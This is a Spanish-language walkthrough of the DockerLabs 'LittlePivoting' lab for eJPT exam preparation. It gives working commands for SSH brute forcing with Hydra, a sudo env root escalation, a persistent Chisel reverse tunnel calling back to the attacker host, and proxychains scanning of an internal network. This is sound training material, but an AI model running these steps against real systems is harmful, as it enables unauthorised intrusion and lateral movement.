# Pivoting en Red Interna — LittlePivoting (DockerLabs)

## Resumen del escenario

El laboratorio simula un entorno con dos redes segmentadas:

- **Red externa (pivoting1):** `10.10.10.0/24` — accesible directamente desde Kali.
- **Red interna (pivoting2):** `20.20.20.0/24` — NO accesible directamente desde Kali; solo alcanzable a través de una máquina intermedia que tiene presencia en ambos segmentos.

El objetivo del ejercicio es exactamente el que evalúa el módulo de **Host & Network Pivoting** de la eJPT v2: comprometer la máquina "puente", y desde ahí construir un túnel que permita atacar la red interna usando las herramientas de Kali como si se estuviera conectado directamente a ella.

---

## Fase 1 — Acceso inicial a la red externa (10.10.10.0/24)

### Herramienta: Hydra

Hydra es una herramienta de ataque de fuerza bruta / diccionario contra múltiples protocolos (SSH, FTP, HTTP, RDP, etc.). Se usó para atacar el servicio SSH de la primera máquina (`10.10.10.2`).

```bash
hydra -l manchi -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.2
```

Resultado: credencial válida `manchi:lovely`.

**Para qué sirve:** obtener credenciales válidas cuando se sospecha o confirma un servicio de autenticación débil. Es habitual en el examen encontrar usuarios válidos (por enumeración previa) y atacar la contraseña con un diccionario.

### Escalada de privilegios: GTFOBins

Tras acceder, se encontró otro vector (usuario `www-data`) con un permiso `sudo` mal configurado:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/env
```

Explotación:

```bash
sudo /usr/bin/env bash
```

**Para qué sirve:** cuando un binario permitido vía `sudo` puede invocar otros programas (como `env`, que ejecuta cualquier comando pasado como argumento), se puede usar para obtener una shell como root sin contraseña. Este patrón está catalogado en GTFOBins y es muy común en la eJPT.

---

## Fase 2 — Reconocimiento del pivote

Una vez con acceso (root) en la máquina comprometida, el paso clave de pivoting es identificar que esa máquina tiene conectividad hacia la red interna que Kali no puede alcanzar.

Como el contenedor era minimalista y no tenía `ip`, `ifconfig` ni `ping`, se usó una herramienta disponible para confirmar la conectividad:

```bash
curl 20.20.20.7
```

Esto devolvió la página default de Apache, confirmando que la máquina comprometida **sí tiene ruta hacia `20.20.20.0/24`**, aunque Kali no la tenga.

**Lección clave:** en sistemas minimalistas (contenedores, dispositivos embebidos), no siempre están disponibles las herramientas de red estándar. Hay que adaptarse con lo que sí esté presente (`curl`, `bash` con `/dev/tcp`, etc.) para confirmar conectividad antes de montar el túnel.

---

## Fase 3 — Construcción del túnel con Chisel

### ¿Qué es Chisel?

Chisel es una herramienta cliente-servidor (un solo binario, escrito en Go) que crea túneles TCP/UDP encapsulados sobre HTTP/WebSocket. Es ideal para pivoting porque:

- No requiere instalación ni dependencias (un solo ejecutable).
- El tráfico del túnel se ve como tráfico HTTP normal, lo que ayuda a evadir filtros de firewall básicos.
- Soporta modo "reverse", útil cuando la máquina víctima está detrás de NAT/firewall y solo puede iniciar conexiones salientes.

### Arquitectura usada

|Rol|Dónde corre|Comando|
|---|---|---|
|Servidor|Kali (atacante)|`sudo ./chisel server -p 8000 --reverse`|
|Cliente|Máquina pivote (víctima)|`./chisel client 10.10.10.1:8000 R:1080:socks`|

**Explicación del flag `R:1080:socks`:** indica que, del lado del servidor (Kali), se debe abrir un puerto local (`1080`) que actúe como **proxy SOCKS5**. Todo el tráfico que llegue a `127.0.0.1:1080` en Kali se reenvía a través del túnel hacia la máquina pivote, que es quien realmente establece la conexión hacia la red interna.

**Por qué "reverse":** la máquina pivote inicia la conexión hacia Kali (no al revés). Esto es importante porque muchas redes/firewalls permiten conexiones salientes pero bloquean las entrantes; con el modo reverse, no se necesita que la víctima tenga un puerto expuesto.

### Errores comunes encontrados y solución

1. **Cerrar la terminal del cliente sin usar `nohup`/`disown` mata el proceso del túnel.** Solución: lanzar el cliente siempre en background persistente:
    
    ```bash
    nohup ./chisel client 10.10.10.1:8000 R:1080:socks > /tmp/chisel.log 2>&1 &
    disown
    ```
    
2. **Procesos duplicados de chisel** (por relanzar el cliente sin matar el anterior) generan conflictos en el túnel. Solución: verificar y limpiar antes de relanzar:
    
    ```bash
    ps aux | grep chisel
    pkill -9 chisel
    ```
    
3. **Confundir en qué máquina corre cada rol.** El servidor SIEMPRE va en Kali (atacante); el cliente SIEMPRE va en la máquina comprometida.
    

---

## Fase 4 — Uso del túnel: Proxychains

### ¿Qué es Proxychains?

Proxychains es una herramienta que intercepta las llamadas de red de cualquier programa (mediante `LD_PRELOAD`) y las redirige a través de uno o varios proxies configurados (en este caso, el SOCKS5 que levantó Chisel en `127.0.0.1:1080`).

Configuración (`/etc/proxychains.conf`):

```
socks5 127.0.0.1 1080
```

Uso:

```bash
proxychains nmap -sT -Pn 20.20.20.0/24
```

**Para qué sirve:** permite usar herramientas normales de Kali (`nmap`, `hydra`, `ssh`, `curl`, etc.) contra la red interna, como si Kali estuviera conectado directamente a ella, sin tener que reescribir ni adaptar esas herramientas.

### Limitaciones importantes detectadas

- **No soporta SYN scan (`-sS`)** porque requiere paquetes raw; solo funciona con **TCP connect scan (`-sT`)**, que sí usa sockets normales que proxychains puede interceptar.
- **`sudo` puede romper `LD_PRELOAD`**, ya que algunas configuraciones de sudo limpian variables de entorno por seguridad. Solución: usar `sudo -E` para preservar el entorno (incluyendo `LD_PRELOAD`):
    
    ```bash
    sudo -E proxychains nmap -p- -sT -n -Pn 20.20.20.7
    ```
    
- **Proxychains 3.1 (versión vieja) no maneja bien alta concurrencia.** Herramientas como `nmap` o `hydra` que abren muchas conexiones en paralelo generan timeouts falsos. Solución: forzar baja concurrencia:
    
    ```bash
    --max-parallelism 1   # para nmap-t 1                  # para hydra
    ```
    
- **`hydra` a través de proxychains puede colgarse en el handshake SSH** incluso con baja concurrencia, sin generar errores visibles. En ese caso, la alternativa más confiable es evitar proxychains para ese ataque específico y usar un **port forward directo** (ver Fase 5).

---

## Fase 5 — Alternativa: Port Forwarding directo con Chisel

En lugar de pasar todo el tráfico por el proxy SOCKS general, Chisel permite crear un túnel dedicado a un solo puerto remoto, mapeado a un puerto local en Kali:

```bash
# En la máquina pivote
nohup ./chisel client 10.10.10.1:8000 R:2222:20.20.20.7:22 > /tmp/chisel_ssh.log 2>&1 &
disown
```

Esto abre el puerto `2222` en Kali, que conecta **directamente** al puerto `22` de `20.20.20.7`, sin pasar por proxychains.

```bash
hydra -l manchi -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://127.0.0.1 -t 4
```

**Ventaja:** mucho más estable para protocolos como SSH que no se comportan bien a través de un proxy SOCKS genérico con herramientas de fuerza bruta.

**Cuándo usar cada técnica:**

|Técnica|Cuándo usarla|
|---|---|
|Proxy SOCKS + Proxychains|Exploración general, múltiples hosts/puertos, herramientas variadas (nmap, navegador, curl)|
|Port forward directo (`R:puerto_local:ip_destino:puerto_destino`)|Ataque dirigido a un servicio específico que falla o es inestable a través del proxy SOCKS (ej. hydra contra SSH)|

---

## Fase 6 — Navegación web a través del túnel (FoxyProxy)

Para ver e interactuar con servicios web de la red interna directamente desde el navegador (no solo con `curl`), se configuró la extensión **FoxyProxy**:

- **Type:** SOCKS5 (no HTTP — error común, ya que el proxy levantado por Chisel es SOCKS, no HTTP)
- **Hostname:** `127.0.0.1`
- **Port:** `1080`
- **Proxy DNS:** activado (para resolver nombres también a través del túnel si es necesario)

**Para qué sirve:** permite navegar visualmente, interactuar con formularios, login, etc. de aplicaciones web alojadas en la red interna, igual que se haría con acceso directo.

---

## Resumen de herramientas usadas

|Herramienta|Función en el pivoting|
|---|---|
|**Hydra**|Ataque de fuerza bruta a servicios de autenticación (SSH) para obtener credenciales válidas|
|**GTFOBins (técnica, no herramienta)**|Identificar binarios con permisos sudo mal configurados para escalar privilegios|
|**Chisel**|Crear el túnel TCP encapsulado (servidor en Kali, cliente en la víctima) que conecta ambas redes|
|**Proxychains**|Redirigir el tráfico de herramientas normales de Kali a través del proxy SOCKS creado por Chisel|
|**Nmap**|Escaneo de puertos y servicios en la red interna, a través del túnel|
|**FoxyProxy**|Configurar el navegador para acceder visualmente a servicios web de la red interna a través del proxy SOCKS|

---

## Conceptos clave para recordar en el examen (eJPT v2)

1. **Pivoting = usar una máquina comprometida como puente** hacia una red que el atacante no puede alcanzar directamente.
2. **Identificar el pivote:** revisar interfaces de red (`ip a`, `ifconfig`) y rutas (`ip route`) en la máquina comprometida para detectar redes adicionales.
3. **Servidor del túnel = atacante (Kali); cliente del túnel = víctima.** En modo reverse, la víctima inicia la conexión hacia el atacante.
4. **TCP connect scan (`-sT`), nunca SYN scan (`-sS`),** al trabajar a través de un proxy SOCKS.
5. **Bajar la concurrencia** (`-t 1`, `--max-parallelism 1`) cuando se usan herramientas de fuerza bruta o escaneo masivo a través de proxychains, especialmente con versiones antiguas.
6. **`sudo -E`** preserva variables de entorno necesarias (como `LD_PRELOAD`) que `sudo` normal puede limpiar por seguridad.
7. Si una herramienta se comporta de forma inestable a través del proxy SOCKS general, considerar un **port forward directo** a un solo puerto/servicio como alternativa.